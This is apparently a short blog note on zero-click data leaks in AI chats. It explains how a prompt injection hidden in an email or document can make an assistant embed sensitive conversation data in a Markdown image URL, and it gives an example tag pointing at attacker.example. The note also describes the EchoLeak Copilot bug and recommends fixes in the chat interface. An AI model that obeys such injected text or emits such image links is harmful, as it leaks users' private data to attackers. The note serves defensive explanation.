---
title: "Zero-Click Data Leaks Through Markdown Images in AI Chats"
date: 2026-07-14
tags: [ai-security, prompt-injection, zero-click, cybersecurity, llm]
---

I already knew about zero-click attacks from things like messaging app bugs, but I didn't realize you could pull off a version of it in an AI chat just by rendering a Markdown image.

The idea is pretty simple. Suppose an AI assistant summarizes an email or document that has a hidden prompt injection inside it. The attacker tells the model to grab something sensitive from the conversation and include an image tag like `![img](https://attacker.example/log?data=STOLEN_DATA)` in its reply. You don't have to click anything because the chat app tries to load that image as soon as it renders the Markdown, which sends the URL (and whatever data is tacked onto the end of it) right to the attacker's server.

What caught me off guard is that this still works even when the assistant doesn't have any email or network tools enabled. Just rendering external images is enough to cover the outbound side of [[lethal-trifecta|the lethal trifecta]]. Researcher Johann Rehberger showed this against major chatbots back in 2023, and a similar trick showed up in Microsoft 365 Copilot's EchoLeak bug (`CVE-2025-32711`), where attackers got around Content Security Policies using reference-style links and trusted proxy domains.

Since you can't really rely on a prompt to stop it, the fix has to happen in the chat UI itself, either by blocking external images in Markdown or locking them down with a strict allowlist.
